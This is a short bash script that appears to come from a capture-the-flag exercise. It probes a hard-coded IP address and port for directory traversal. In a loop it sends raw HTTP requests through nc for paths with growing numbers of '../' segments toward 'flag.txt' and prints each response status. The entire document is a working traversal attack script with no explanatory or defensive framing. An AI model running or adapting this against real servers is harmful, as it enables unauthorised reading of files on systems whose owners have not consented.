#!/bin/bash
for i in $(seq 1 15); do
    dots=""
    for j in $(seq 1 $i); do dots="${dots}../"; done
    path="/static/${dots}flag.txt"
    echo -n "Depth $i: $path -> "
    resp=$(printf "GET $path HTTP/1.0\r\nHost: x\r\n\r\n" | timeout 10 nc 45.56.66.96 7789 2>/dev/null)
    status=$(echo "$resp" | head -1)
    echo "$status"
    sleep 1
done
